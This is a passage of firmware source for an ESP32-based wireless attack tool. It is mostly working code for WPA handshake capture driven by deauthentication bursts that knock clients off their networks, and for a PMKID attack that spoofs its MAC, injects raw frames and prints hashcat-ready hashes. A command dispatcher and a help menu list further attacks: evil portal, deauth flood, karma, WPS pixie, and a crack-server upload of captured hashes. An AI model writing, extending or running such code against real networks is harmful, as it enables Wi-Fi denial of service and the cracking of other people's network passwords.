            LOG_printf(C_CYAN "[hs] M3 ANonce captured\n");
            if (!s->gotMsg1) s->gotMsg1 = true;
            if (s->gotMsg2) {
                s->complete = true;
                LOG_printf(C_GREEN "[hs] M3+M2 — HANDSHAKE COMPLETE (ANonce from M3)\n");
                hsReportSession(s);
                s->gotMsg1 = s->gotMsg2 = false; s->complete = false;
            }
        }

        vPortFree(item);
    }

    // Drain remaining items and delete queue on exit
    HsPkt *leftover;
    while (xQueueReceive(s_hsQueue, &leftover, 0) == pdTRUE) vPortFree(leftover);
    vQueueDelete(s_hsQueue);
    s_hsQueue = nullptr;
    // Signal hsTaskFn that we are done — must be before vTaskDelete
    if (s_hsWorkerDone) xSemaphoreGive(s_hsWorkerDone);
    vTaskDelete(nullptr);
}

static TaskHandle_t s_hsWorkerTask = nullptr;

static void hsTaskFn(void *arg) {
    uint32_t durMs = (uint32_t)(uintptr_t)arg;
    bool hopAll = (s_hsChannel == 0);

    // Create packet queue + start worker before enabling promiscuous
    s_hsWorkerStop = false;
    memset(s_hsSessions, 0, sizeof(s_hsSessions));  // clear stale sessions
    s_hsEapolCh = 0;
    // Semaphore for safe shutdown — worker gives it before vTaskDelete
    if (s_hsWorkerDone) vSemaphoreDelete(s_hsWorkerDone);
    s_hsWorkerDone = xSemaphoreCreateBinary();
    if (!s_hsQueue) {
        s_hsQueue = xQueueCreate(HS_QUEUE_LEN, sizeof(HsPkt*));
    } else {
        HsPkt *tmp; while (xQueueReceive(s_hsQueue, &tmp, 0) == pdTRUE) vPortFree(tmp);
    }
    xTaskCreate(hsWorkerFn, "hs_worker", 6144, nullptr, 4, &s_hsWorkerTask);

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA
                                                 | WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(hsCb);
    esp_wifi_set_promiscuous(true);

    s_hsActive = true;
    unsigned long end = millis() + (durMs > 0 ? durMs : 0xFFFFFFFFUL);

    if (!hopAll) {
        // Single channel mode — deauth every 5s to trigger full handshake
        if (s_hsChannel <= 14) esp_wifi_set_band(WIFI_BAND_2G);
        else                    esp_wifi_set_band(WIFI_BAND_5G);
        delay(20);
        esp_wifi_set_channel(s_hsChannel, WIFI_SECOND_CHAN_NONE);
        LOG_printf(C_CYAN "[hs] started ch=%d dur=%lus (auto-deauth every 5s)\n",
            s_hsChannel, (unsigned long)(durMs/1000));

        bool anyTarget = (s_hsTargetBssid[0]|s_hsTargetBssid[1]|s_hsTargetBssid[2]|
                          s_hsTargetBssid[3]|s_hsTargetBssid[4]|s_hsTargetBssid[5])!=0;

        unsigned long lastDeauth = 0;
        while (!s_hsStop && millis() < end) {
            // Check if we got a complete handshake
            bool got = false;
            for (int si=0; si<HS_MAX_SESSIONS; si++) {
                if (s_hsSessions[si].gotMsg1 && s_hsSessions[si].gotMsg2) { got=true; break; }
            }
            if (got) break;

            // Deauth every 5s if we have target BSSID
            // NOTE: keep promiscuous ON during TX — deauth flood proves TX works
            // with promiscuous enabled, and toggling it off creates a blind window
            // that can swallow the incoming EAPOL M1.
            if (anyTarget && millis() - lastDeauth > 5000) {
                uint8_t df[26] = {0xC0,0x00,0x3A,0x01,
                    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF, // dst=broadcast
                    0x00,0x00,0x00,0x00,0x00,0x00, // src=AP
                    0x00,0x00,0x00,0x00,0x00,0x00, // bssid=AP
                    0x00,0x00,0x02,0x00};           // reason=2
                memcpy(df+10, s_hsTargetBssid, 6);
                memcpy(df+16, s_hsTargetBssid, 6);

                // AP→broadcast — short burst, radio never leaves RX
                for (int i=0;i<10;i++) {
                    df[22]=(uint8_t)(i*0x10);
                    esp_wifi_80211_tx(WIFI_IF_STA,df,26,false);
                    delay(4);
                }

                // Find client and deauth specifically
                for (int si=0; si<HS_MAX_SESSIONS; si++) {
                    if (memcmp(s_hsSessions[si].bssid, s_hsTargetBssid, 6)==0 &&
                        memcmp(s_hsSessions[si].client,"\x00\x00\x00\x00\x00\x00",6)!=0) {
                        uint8_t *cl = s_hsSessions[si].client;
                        // AP→client (r2)
                        memcpy(df+4, cl, 6);
                        for (int i=0;i<8;i++) { df[22]=(uint8_t)((i+15)*0x10); esp_wifi_80211_tx(WIFI_IF_STA,df,26,false); delay(4); }
                        // Client→AP (r3)
                        memcpy(df+4,  s_hsTargetBssid, 6);
                        memcpy(df+10, cl,              6);
                        df[24]=0x03;
                        for (int i=0;i<8;i++) { df[22]=(uint8_t)((i+25)*0x10); esp_wifi_80211_tx(WIFI_IF_STA,df,26,false); delay(4); }
                        break;
                    }
                }

                // NO set_promiscuous(true) here — it was reconfiguring the filter and
                // briefly restarting RX, swallowing the M1 that lands ~50ms after deauth.
                LOG_printf(C_YELLOW "[hs] deauth sent — RX stayed ON\n");
                lastDeauth = millis();
            }

            vTaskDelay(pdMS_TO_TICKS(100));
        }
    } else {
        // Channel hop mode — 2s per channel on 2.4GHz, 1.5s on 5GHz
        // When EAPOL detected on a channel, lock onto it and deauth to trigger full handshake
        static const uint8_t CH_2G[] = {1,6,11,2,3,4,5,7,8,9,10,12,13};
        static const uint8_t CH_5G[] = {36,40,44,48,52,56,60,64,100,104,108,112,116,132,136,140,144,149,153,157,161,165};
        const int N2G = sizeof(CH_2G);
        const int N5G = sizeof(CH_5G);
        s_hsEapolCh = 0;
        LOG_printf(C_CYAN "[hs] all-channel hop mode dur=%lus\n", (unsigned long)(durMs/1000));

        while (!s_hsStop && millis() < end) {
            // Check if EAPOL was detected — lock and wait
            if (s_hsEapolCh != 0) {
                uint8_t lockCh = s_hsEapolCh;
                LOG_printf(C_YELLOW "[hs] EAPOL detected on ch=%d — locking for 15s\n", lockCh);

                // Deauth strategy to clear PMKSA cache and force full 4-way handshake:
                // 1. AP→broadcast (reason=2: prev auth not valid) — clears all clients
                // 2. AP→specific client (if known)
                // 3. Client→AP (reason=3: leaving BSS) — ép client xóa PMK cache phía mình
                uint8_t apMac[6] = {0}, clMac[6] = {0};
                bool hasAp = false, hasCl = false;

                // Get AP/Client MAC from sessions or target
                for (int si = 0; si < HS_MAX_SESSIONS; si++) {
                    if (memcmp(s_hsSessions[si].bssid,"\x00\x00\x00\x00\x00\x00",6)!=0) {
                        memcpy(apMac, s_hsSessions[si].bssid,  6); hasAp = true;
                        memcpy(clMac, s_hsSessions[si].client, 6); hasCl = true;
                        break;
                    }
                }
                bool anyTarget = (s_hsTargetBssid[0]|s_hsTargetBssid[1]|s_hsTargetBssid[2]|
                                  s_hsTargetBssid[3]|s_hsTargetBssid[4]|s_hsTargetBssid[5])!=0;
                if (!hasAp && anyTarget) { memcpy(apMac, s_hsTargetBssid, 6); hasAp = true; }

                if (hasAp) {
                    // Disable promiscuous during TX to avoid race condition
                    esp_wifi_set_promiscuous(false);
                    delay(50);

                    uint8_t df[26] = {0xC0,0x00,0x3A,0x01,
                        0x00,0x00,0x00,0x00,0x00,0x00, // dst
                        0x00,0x00,0x00,0x00,0x00,0x00, // src
                        0x00,0x00,0x00,0x00,0x00,0x00, // bssid
                        0x00,0x00,0x02,0x00};           // seq, reason=2

                    // Burst 1: AP→broadcast — short burst, RX stays ON
                    memset(df+4, 0xFF, 6);
                    memcpy(df+10, apMac, 6);
                    memcpy(df+16, apMac, 6);
                    for (int di=0; di<10; di++) {
                        df[22]=(uint8_t)(di*0x10);
                        esp_wifi_80211_tx(WIFI_IF_STA, df, sizeof(df), false);
                        delay(4);
                    }

                    // Burst 2: AP→client
                    if (hasCl) {
                        memcpy(df+4, clMac, 6);
                        for (int di=0; di<8; di++) {
                            df[22]=(uint8_t)((di+15)*0x10);
                            esp_wifi_80211_tx(WIFI_IF_STA, df, sizeof(df), false);
                            delay(4);
                        }
                    }

                    // Burst 3: Client→AP (reason=3)
                    if (hasCl) {
                        memcpy(df+4,  apMac, 6);
                        memcpy(df+10, clMac, 6);
                        memcpy(df+16, apMac, 6);
                        df[24] = 0x03;
                        for (int di=0; di<8; di++) {
                            df[22]=(uint8_t)((di+25)*0x10);
                            esp_wifi_80211_tx(WIFI_IF_STA, df, sizeof(df), false);
                            delay(4);
                        }
                        LOG_printf(C_YELLOW "[hs] deauths sent — RX stayed ON, catching M1\n");
                    } else {
                        LOG_printf(C_YELLOW "[hs] deauths sent — RX stayed ON\n");
                    }

                    // NO re-enable here: filter reconfig restarts RX and swallows M1.
                }

                // Wait up to 15s for complete handshake
                unsigned long lockEnd = millis() + 15000;
                while (!s_hsStop && millis() < lockEnd) {
                    // Check if any session got complete
                    bool got = false;
                    for (int si = 0; si < HS_MAX_SESSIONS; si++) {
                        if (s_hsSessions[si].gotMsg1 && s_hsSessions[si].gotMsg2) {
                            got = true; break;
                        }
                    }
                    if (got) break;
                    vTaskDelay(pdMS_TO_TICKS(100));
                }

                s_hsEapolCh = 0; // reset for next detection
                continue;        // resume hopping
            }

            // 2.4 GHz — 2s each
            esp_wifi_set_band(WIFI_BAND_2G);
            for (int i = 0; i < N2G && !s_hsStop && millis() < end && s_hsEapolCh == 0; i++) {
                esp_wifi_set_channel(CH_2G[i], WIFI_SECOND_CHAN_NONE);
                LOG_printf(C_WHITE "[hs] ch=%d\n", CH_2G[i]);
                vTaskDelay(pdMS_TO_TICKS(2000));
            }
            if (s_hsEapolCh != 0) continue;

            // 5 GHz — 1.5s each
            esp_wifi_set_band(WIFI_BAND_5G);
            for (int i = 0; i < N5G && !s_hsStop && millis() < end && s_hsEapolCh == 0; i++) {
                esp_wifi_set_channel(CH_5G[i], WIFI_SECOND_CHAN_NONE);
                LOG_printf(C_WHITE "[hs] ch=%d\n", CH_5G[i]);
                vTaskDelay(pdMS_TO_TICKS(1500));
            }
        }
    }

    s_hsActive = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_band(WIFI_BAND_2G);

    // Signal worker to stop — worker will drain, delete queue, give semaphore, then vTaskDelete
    s_hsWorkerStop = true;
    if (s_hsWorkerTask && s_hsWorkerDone) {
        // Wait for worker to signal completion (max 2s) — safe, no dangling handle dereference
        xSemaphoreTake(s_hsWorkerDone, pdMS_TO_TICKS(2000));
        s_hsWorkerTask = nullptr;
    }
    // Queue already deleted by worker on exit — do NOT touch here

    LOG_printf(C_YELLOW "[hs] stopped\n");
    s_hsTask = nullptr;
    vTaskDelete(nullptr);
}

static void handleHandshakeStart(const uint8_t *p, uint8_t plen) {
    if (plen < 7) { sendNack(C5_ERR_INVALID_FRAME); return; }
    memcpy(s_hsTargetBssid, p, 6);
    s_hsChannel = p[6];
    uint8_t  sec   = plen > 7 ? p[7] : 30;
    uint32_t durMs = sec > 0 ? (uint32_t)sec * 1000 : 0;

    if (s_hsTask) {
        s_hsStop = true;
        unsigned long t = millis();
        while (s_hsTask && millis()-t < 1000) delay(10);
    }

    memset(s_hsSessions, 0, sizeof(s_hsSessions));
    s_hsStop = false;

    if (!taskCreate(hsTaskFn, "hs", 4096, (void*)(uintptr_t)durMs, 4, &s_hsTask)) return;
    taskRegAdd("handshake", &s_hsTask, &s_hsStop, RES_PROMISCUOUS | RES_TX_INJECT);
    sendAck();
}

static void handleHandshakeStop() {
    s_hsStop = true;
    unsigned long t = millis();
    while (s_hsTask && millis()-t < 1000) delay(10);
    sendAck();
}

// =====================================================================
// PMKID Attack — Raw frame injection (phase1: Beacon RSN IE, phase2: Auth+Assoc+M1)
// =====================================================================
static bool        s_pmkidActive   = false;
static bool        s_pmkidStop     = false;
static bool        s_pmkidGotM1    = false;
static TaskHandle_t s_pmkidTask    = nullptr;
static uint8_t     s_pmkidApMac[6];
static uint8_t     s_pmkidOurMac[6];
static uint8_t     s_pmkidCh;
static char        s_pmkidSsid[33];
static uint8_t     s_pmkidSsidLen;
static uint8_t     s_pmkidRsnIe[64];
static uint8_t     s_pmkidRsnLen  = 0;
static uint8_t     s_pmkidAuthDone  = 0;
static uint8_t     s_pmkidAssocDone = 0;

// Phase 1: sniff Beacon to get RSN IE
static void pmkidBeaconCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_pmkidActive || s_pmkidRsnLen > 0) return;
    if (type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload; uint16_t plen = pkt->rx_ctrl.sig_len;
    if (plen < 36 || d[0] != 0x80) return;
    if (memcmp(d + 16, s_pmkidApMac, 6) != 0) return;
    uint16_t off = 36;
    while (off + 2 <= plen) {
        uint8_t id = d[off], len = d[off+1];
        if (off + 2 + len > plen) break;
        if (id == 0 && !s_pmkidSsidLen) {
            s_pmkidSsidLen = len > 32 ? 32 : len;
            memcpy(s_pmkidSsid, d+off+2, s_pmkidSsidLen); s_pmkidSsid[s_pmkidSsidLen]=0;
        } else if (id == 48 && len+2 <= (uint8_t)sizeof(s_pmkidRsnIe)) {
            memcpy(s_pmkidRsnIe, d+off, len+2); s_pmkidRsnLen = len+2;
            LOG_printf(C_GREEN "[pmkid] RSN IE %dB, SSID='%s'" C_RESET "\n", s_pmkidRsnLen, s_pmkidSsid);
            return;
        }
        off += 2 + len;
    }
}

// Phase 2: listen for Auth Resp / Assoc Resp / EAPOL M1
static void pmkidRxCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_pmkidActive) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload; uint16_t plen = pkt->rx_ctrl.sig_len;
    if (plen < 24) return;
    const uint8_t *src = d+10; uint8_t fc0 = d[0];
    if (memcmp(src, s_pmkidApMac, 6) != 0) return;
    // Auth Response
    if (fc0 == 0xB0 && plen >= 30) {
        uint16_t st = ((uint16_t)d[28])|(((uint16_t)d[29])<<8);
        LOG_printf(C_CYAN "[pmkid] Auth Resp status=%d" C_RESET "\n", st);
        if (st == 0) s_pmkidAuthDone = 1; return;
    }
    // Assoc Response
    if (fc0 == 0x10 && plen >= 28) {
        uint16_t st = ((uint16_t)d[26])|(((uint16_t)d[27])<<8);
        LOG_printf(C_CYAN "[pmkid] Assoc Resp status=%d" C_RESET "\n", st);
        if (st == 0) s_pmkidAssocDone = 1; return;
    }
    // Data frame with EAPOL
    if ((fc0 & 0x0C) != 0x08 || !(d[1] & 0x02)) return;
    uint8_t hdrLen = ((fc0>>4)&0x08) ? 26 : 24;
    if (plen < (uint16_t)(hdrLen+10)) return;
    const uint8_t *plc = d+hdrLen;
    if (plc[6] != 0x88 || plc[7] != 0x8E) return;
    const uint8_t *eapol = plc+8; uint16_t erem = plen-hdrLen-8;
    if (erem < 99 || eapol[1] != 0x03) return;
    // Key Info: eapol[5]=high, eapol[6]=low (hostapd/wpa_supplicant definition)
    // WPA_KEY_INFO_ACK         = BIT(7)  → eapol[6] & 0x80
    // WPA_KEY_INFO_MIC         = BIT(8)  → eapol[5] & 0x01
    // WPA_KEY_INFO_ENCR_KEY_DATA = BIT(12) → eapol[5] & 0x10
    bool key_ack = (eapol[6] & 0x80) != 0;  // bit 7
    bool key_mic = (eapol[5] & 0x01) != 0;  // bit 8
    bool key_enc = (eapol[5] & 0x10) != 0;  // bit 12
    LOG_printf("[pmkid] EAPOL-Key hi=0x%02x lo=0x%02x ack=%d mic=%d enc=%d\n",
        eapol[5], eapol[6], key_ack, key_mic, key_enc);
    if (!(key_ack && !key_mic && !key_enc)) return;
    LOG_printf(C_GREEN C_BRIGHT "[pmkid] Got M1!" C_RESET "\n");
    s_pmkidGotM1 = true;
    // Extract PMKID from Key Data (KDLen at eapol[97-98], data at eapol+99)
    uint16_t kdLen = ((uint16_t)eapol[97]<<8)|eapol[98];
    if (kdLen == 0 || (int)(erem-99) < (int)kdLen) {
        LOG_printf(C_YELLOW "[pmkid] M1 no Key Data" C_RESET "\n"); s_pmkidStop=true; return;
    }
    const uint8_t *kd = eapol+99;
    for (int i=0; i+22<=(int)kdLen; i++) {
        if (kd[i]==0xDD&&kd[i+1]==0x14&&kd[i+2]==0x00&&kd[i+3]==0x0F&&kd[i+4]==0xAC&&kd[i+5]==0x04) {
            const uint8_t *pv = kd+i+6;
            LOG_printf(C_GREEN C_BRIGHT "[pmkid] PMKID: ");
            for(int j=0;j<16;j++) LOG_printf("%02x",pv[j]);
            LOG_printf(C_RESET "\n" C_YELLOW "[pmkid] hashcat: ");
            for(int j=0;j<16;j++) LOG_printf("%02x",pv[j]); LOG_printf("*");
            for(int j=0;j<6;j++) LOG_printf("%02x",s_pmkidApMac[j]); LOG_printf("*");
            for(int j=0;j<6;j++) LOG_printf("%02x",s_pmkidOurMac[j]); LOG_printf("*");
            for(int j=0;j<s_pmkidSsidLen;j++) LOG_printf("%02x",(uint8_t)s_pmkidSsid[j]);
            LOG_printf(C_RESET "\n");
            s_pmkidStop=true; return;
        }
    }
    LOG_printf(C_YELLOW "[pmkid] M1 Key Data but no PMKID KDE" C_RESET "\n"); s_pmkidStop=true;
}

static uint16_t pmkidBuildAuth(uint8_t *o, const uint8_t *bssid, const uint8_t *me) {
    uint8_t *p=o;
    *p++=0xB0;*p++=0x00;*p++=0x00;*p++=0x00;
    memcpy(p,bssid,6);p+=6; memcpy(p,me,6);p+=6; memcpy(p,bssid,6);p+=6;
    *p++=0x00;*p++=0x00; *p++=0x00;*p++=0x00; *p++=0x01;*p++=0x00; *p++=0x00;*p++=0x00;
    return (uint16_t)(p-o);
}

static uint16_t pmkidBuildAssoc(uint8_t *o, const uint8_t *bssid, const uint8_t *me,
                                 const uint8_t *ssid, uint8_t ssidLen,
                                 const uint8_t *rsnIe, uint8_t rsnLen) {
    uint8_t *p=o;
    *p++=0x00;*p++=0x00;*p++=0x00;*p++=0x00;
    memcpy(p,bssid,6);p+=6; memcpy(p,me,6);p+=6; memcpy(p,bssid,6);p+=6;
    *p++=0x00;*p++=0x00; *p++=0x11;*p++=0x04; *p++=0x0A;*p++=0x00;
    *p++=0x00;*p++=ssidLen; memcpy(p,ssid,ssidLen); p+=ssidLen;
    *p++=0x01;*p++=0x08;*p++=0x82;*p++=0x84;*p++=0x8B;*p++=0x96;
    *p++=0x0C;*p++=0x12;*p++=0x18;*p++=0x24;
    if (rsnIe && rsnLen>=4) { memcpy(p,rsnIe,rsnLen); p+=rsnLen; }
    else {
        *p++=0x30;*p++=0x14;*p++=0x01;*p++=0x00;
        *p++=0x00;*p++=0x0F;*p++=0xAC;*p++=0x04;
        *p++=0x01;*p++=0x00;*p++=0x00;*p++=0x0F;*p++=0xAC;*p++=0x04;
        *p++=0x01;*p++=0x00;*p++=0x00;*p++=0x0F;*p++=0xAC;*p++=0x02;
        *p++=0x00;*p++=0x00;*p++=0x00;*p++=0x00;
    }
    return (uint16_t)(p-o);
}

static void pmkidTaskFn(void *) {
    uint8_t origMac[6]; esp_wifi_get_mac(WIFI_IF_STA, origMac);
    esp_wifi_set_promiscuous(false); WiFi.disconnect(true); delay(200);
    WiFi.mode(WIFI_OFF); delay(100); WiFi.mode(WIFI_STA); delay(300);
    for (int i=0;i<6;i++) s_pmkidOurMac[i]=esp_random()&0xFF;
    s_pmkidOurMac[0]=(s_pmkidOurMac[0]&0xFE)|0x02;
    esp_wifi_set_mac(WIFI_IF_STA, s_pmkidOurMac);
    LOG_printf(C_CYAN "[pmkid] our MAC=%02x:%02x:%02x:%02x:%02x:%02x ch=%d" C_RESET "\n",
        s_pmkidOurMac[0],s_pmkidOurMac[1],s_pmkidOurMac[2],
        s_pmkidOurMac[3],s_pmkidOurMac[4],s_pmkidOurMac[5], s_pmkidCh);
    if (s_pmkidCh<=14) esp_wifi_set_band(WIFI_BAND_2G); else esp_wifi_set_band(WIFI_BAND_5G);
    delay(50); esp_wifi_set_channel(s_pmkidCh, WIFI_SECOND_CHAN_NONE);
    s_pmkidActive = true;
    // Phase 1: Beacon
    LOG_printf(C_CYAN "[pmkid] ph1: Beacon RSN IE..." C_RESET "\n");
    { wifi_promiscuous_filter_t f={.filter_mask=WIFI_PROMIS_FILTER_MASK_MGMT};
      esp_wifi_set_promiscuous_filter(&f); esp_wifi_set_promiscuous_rx_cb(pmkidBeaconCb); esp_wifi_set_promiscuous(true); }
    { unsigned long t=millis(); while(s_pmkidRsnLen==0&&!s_pmkidStop&&millis()-t<3000) vTaskDelay(pdMS_TO_TICKS(50)); }
    if (s_pmkidRsnLen==0) { LOG_printf(C_RED "[pmkid] no Beacon — abort" C_RESET "\n"); goto cleanup; }
    // Phase 2: Auth+Assoc
    LOG_printf(C_CYAN "[pmkid] ph2: Auth+Assoc, wait M1..." C_RESET "\n");
    { wifi_promiscuous_filter_t f={.filter_mask=WIFI_PROMIS_FILTER_MASK_MGMT|WIFI_PROMIS_FILTER_MASK_DATA};
      esp_wifi_set_promiscuous_filter(&f); esp_wifi_set_promiscuous_rx_cb(pmkidRxCb); }
    { uint8_t fr[256]; uint16_t fl;
      fl=pmkidBuildAuth(fr,s_pmkidApMac,s_pmkidOurMac);
      esp_wifi_80211_tx(WIFI_IF_STA,fr,fl,false); LOG_printf("[pmkid] sent Auth\n");
      { unsigned long t=millis(); while(!s_pmkidAuthDone&&millis()-t<500&&!s_pmkidStop) vTaskDelay(pdMS_TO_TICKS(20)); }
      if (!s_pmkidAuthDone) {
          for(int r=0;r<3&&!s_pmkidAuthDone;r++){esp_wifi_80211_tx(WIFI_IF_STA,fr,fl,false);vTaskDelay(pdMS_TO_TICKS(100));}
      }
      if (!s_pmkidAuthDone) { LOG_printf(C_RED "[pmkid] Auth failed" C_RESET "\n"); goto cleanup; }
      fl=pmkidBuildAssoc(fr,s_pmkidApMac,s_pmkidOurMac,(const uint8_t*)s_pmkidSsid,s_pmkidSsidLen,s_pmkidRsnIe,s_pmkidRsnLen);
      // Switch to DATA+MGMT filter to catch EAPOL M1 BEFORE sending Assoc
      { wifi_promiscuous_filter_t f2={.filter_mask=WIFI_PROMIS_FILTER_MASK_DATA|WIFI_PROMIS_FILTER_MASK_MGMT};
        esp_wifi_set_promiscuous_filter(&f2); esp_wifi_set_promiscuous_rx_cb(pmkidRxCb); }
      esp_wifi_80211_tx(WIFI_IF_STA,fr,fl,false); LOG_printf("[pmkid] sent Assoc\n");
      { unsigned long t=millis(); while(!s_pmkidStop&&!s_pmkidGotM1&&millis()-t<5000) vTaskDelay(pdMS_TO_TICKS(50)); }
      if (!s_pmkidGotM1) LOG_printf(C_RED "[pmkid] timeout — M1 missing" C_RESET "\n");
    }
cleanup:
    s_pmkidActive=false; esp_wifi_set_promiscuous(false); delay(100);
    esp_wifi_set_mac(WIFI_IF_STA,origMac); delay(100); WiFi.mode(WIFI_STA);
    s_pmkidTask=nullptr; vTaskDelete(nullptr);
}

static void handlePmkidAttack(const uint8_t *p, uint8_t plen) {
    if (plen < 8) { sendNack(C5_ERR_INVALID_FRAME); return; }
    if (s_pmkidTask) { s_pmkidStop=true; unsigned long t=millis(); while(s_pmkidTask&&millis()-t<2000)delay(10); }
    memcpy(s_pmkidApMac,p,6); s_pmkidCh=p[6]; s_pmkidSsidLen=p[7];
    if (s_pmkidSsidLen>32) s_pmkidSsidLen=32;
    memcpy(s_pmkidSsid,p+8,s_pmkidSsidLen); s_pmkidSsid[s_pmkidSsidLen]=0;
    s_pmkidStop=false; s_pmkidGotM1=false; s_pmkidAuthDone=0; s_pmkidAssocDone=0; s_pmkidRsnLen=0;
    if (!taskCreate(pmkidTaskFn, "pmkid", 8192, nullptr, 4, &s_pmkidTask)) return;
    taskRegAdd("pmkid", &s_pmkidTask, &s_pmkidStop, RES_PROMISCUOUS | RES_TX_INJECT);
    sendAck();
}

static void handlePmkidStop() {
    s_pmkidStop=true; unsigned long t=millis();
    while(s_pmkidTask&&millis()-t<2000)delay(10);
    sendAck();
}

// =====================================================================
// Dispatcher — viaBle=true routes all responses via BLE instead of UART
// =====================================================================
static void dispatch(uint8_t cmd, const uint8_t *p, uint8_t plen, bool viaBle = false) {
    s_viaBle = viaBle;  // set global so all handlers route correctly
    switch(cmd){
    case C5_CMD_PING:              sendAck(viaBle); break;
    case C5_CMD_RESET:             sendAck(viaBle); delay(100); ESP.restart(); break;
    case C5_CMD_WIFI_SCAN:         handleWifiScan(p,plen); break;
    case C5_CMD_WIFI_CONNECT:      handleWifiConnect(p,plen); break;
    case C5_CMD_WIFI_DISCONNECT:   WiFi.disconnect(true); wifiConnected=false; sendAck(viaBle); break;
    case C5_CMD_WIFI_GET_IP: {
        uint8_t buf[12]; IPAddress ip=WiFi.localIP(),gw=WiFi.gatewayIP(),nm=WiFi.subnetMask();
        for(int i=0;i<4;i++){buf[i]=ip[i];buf[4+i]=gw[i];buf[8+i]=nm[i];}
        sendFrame(C5_RSP_WIFI_IP,buf,12,viaBle); break;
    }
    case C5_CMD_WIFI_SET_CHANNEL:  if(plen>0)esp_wifi_set_channel(p[0],WIFI_SECOND_CHAN_NONE); sendAck(viaBle); break;
    case C5_CMD_AP_START:          handleApStart(p,plen); break;
    case C5_CMD_AP_STOP:           WiFi.softAPdisconnect(true); apActive=false; sendAck(viaBle); break;
    case C5_CMD_DEAUTH_START:      handleDeauthStart(p,plen); break;
    case C5_CMD_DEAUTH_STOP:       handleDeauthStop(); break;
    case C5_CMD_EVIL_PORTAL_START: handleEvilPortalStart(p,plen); break;
    case C5_CMD_EVIL_PORTAL_STOP:  handleEvilPortalStop(); break;
    case C5_CMD_KARMA_START:       handleKarmaStart(); break;
    case C5_CMD_KARMA_STOP:        handleKarmaStop(); break;
    case C5_CMD_JAM_DETECT_START:  handleJamDetectStart(p,plen); break;
    case C5_CMD_JAM_DETECT_STOP:   handleJamDetectStop(); break;
    case C5_CMD_NETCUT_START:      handleNetcutStart(p,plen); break;
    case C5_CMD_NETCUT_STOP:       handleNetcutStop(); break;
    case C5_CMD_RESPONDER_START:   handleResponderStart(p,plen); break;
    case C5_CMD_RESPONDER_STOP:    handleResponderStop(); break;
    case C5_CMD_SOCKS_START:       handleSocksStart(p,plen); break;
    case C5_CMD_SOCKS_STOP:        handleSocksStop(); break;
    case C5_CMD_SNIFF_START:       handleSniffStart(p,plen); break;
    case C5_CMD_SNIFF_STOP:        handleSniffStop(); break;
    case C5_CMD_SNIFF_SET_CHANNEL: if(plen>0)esp_wifi_set_channel(p[0],WIFI_SECOND_CHAN_NONE); sendAck(viaBle); break;
    case C5_CMD_PKT_INJECT:        handleInjectPacket(p,plen); break;
    case C5_CMD_CHANNEL_ANALYZER:  handleChannelAnalyzer(p,plen); break;
    case C5_CMD_BEACON_FLOOD_START: handleBeaconFloodStart(p,plen); break;
    case C5_CMD_BEACON_FLOOD_STOP:  handleBeaconFloodStop(); break;
    case C5_CMD_DEAUTH_FLOOD_START: handleDeauthFloodStart(p,plen); break;
    case C5_CMD_DEAUTH_FLOOD_STOP:  handleDeauthFloodStop(); break;
    case C5_CMD_HANDSHAKE_START:    handleHandshakeStart(p,plen); break;
    case C5_CMD_HANDSHAKE_STOP:     handleHandshakeStop(); break;
    case C5_CMD_PMKID_ATTACK:       handlePmkidAttack(p,plen); break;
    case C5_CMD_PMKID_STOP:         handlePmkidStop(); break;
    case C5_CMD_AP_FINGER:          handleApFinger(p,plen); break;
    case C5_CMD_CH_SCAN:            handleChScan(p,plen); break;
    case C5_CMD_FP_STOP:            handleFpStop(); break;
    case C5_CMD_PROBE_SNIFF_START:  handleProbeSniffStart(p,plen); break;
    case C5_CMD_PROBE_SNIFF_STOP:   handleProbeSniffStop(); break;
    case C5_CMD_WPS_PIXIE_START:    handleWpsPixieStart(p,plen); break;
    case C5_CMD_WPS_PIXIE_STOP:     handleWpsPixieStop(); break;
    default:                        sendNack(C5_ERR_UNKNOWN_CMD); break;
    }
    s_viaBle = false;  // clear after dispatch
}

// =====================================================================
// Serial terminal
// =====================================================================
static void handleSerialCmd(const String &line) {
    Print *out = bleTerminalGetOutput();
    if (line=="help") {
        out->println("=== WiFi ===");
        out->println("scan");
        out->println("connect <ssid> [pass]");
        out->println("connect <bssid> <ch> <ssid> [pass]");
        out->println("disconnect | ip | status");
        out->println("ap <ssid> [pass] | apstop");
        out->println("ch <n>  — set channel");
        out->println("clients <bssid> <ch> [sec]  — list associated clients");
        out->println("");
        out->println("=== Deauth ===");
        out->println("deauth <bssid> [client] [ch]  — single target deauth");
        out->println("deauthstop");
        out->println("deauthflood [2.4G|5G|all]  — flood all APs on band");
        out->println("deauthfloodstop");
        out->println("deauthperf [eco|normal|redline]  — TX rate / temperature tradeoff (redline: WARNING hot)");
        out->println("");
        out->println("=== Handshake / PMKID ===");
        out->println("handshake <bssid> <ch|all> [sec]  — capture WPA handshake");
        out->println("handshakestop");
        out->println("pmkid <bssid> <ch>  — capture PMKID (no client needed)");
        out->println("crackserver <host:port>  — auto-upload HS/PMKID for cracking");
        out->println("");
        out->println("=== Recon ===");
        out->println("sniff <ch> [filter]  — raw frame sniffer");
        out->println("sniffstop");
        out->println("apfinger <ch> [sec=15]  — fingerprint APs on channel");
        out->println("chscan [sec=30]  — hop all channels, find APs");
        out->println("fpstop  — stop apfinger/chscan");
        out->println("probe [ch]  — sniff probe requests");
        out->println("probestop");
        out->println("radar <bssid>  — continuous distance estimation every 5s");
        out->println("radarstop");
        out->println("");
        out->println("=== WIDS ===");
        out->println("wids       — start Wireless Intrusion Detection (passive, channel-hop)");
        out->println("widsstop   — stop WIDS");
        out->println("clientscan [sec=15]  — sniff all channels for client devices");
        out->println("clientscanstop");
        out->println("radar <bssid> [sec=10]  — RSSI distance estimator");
        out->println("wpspixie <bssid> <ch>  — WPS info capture (E-Hash1/2, AuthKey; E-SNonce not yet decrypted)");
        out->println("wpsstop");
        out->println("");
        out->println("=== Jamming ===");
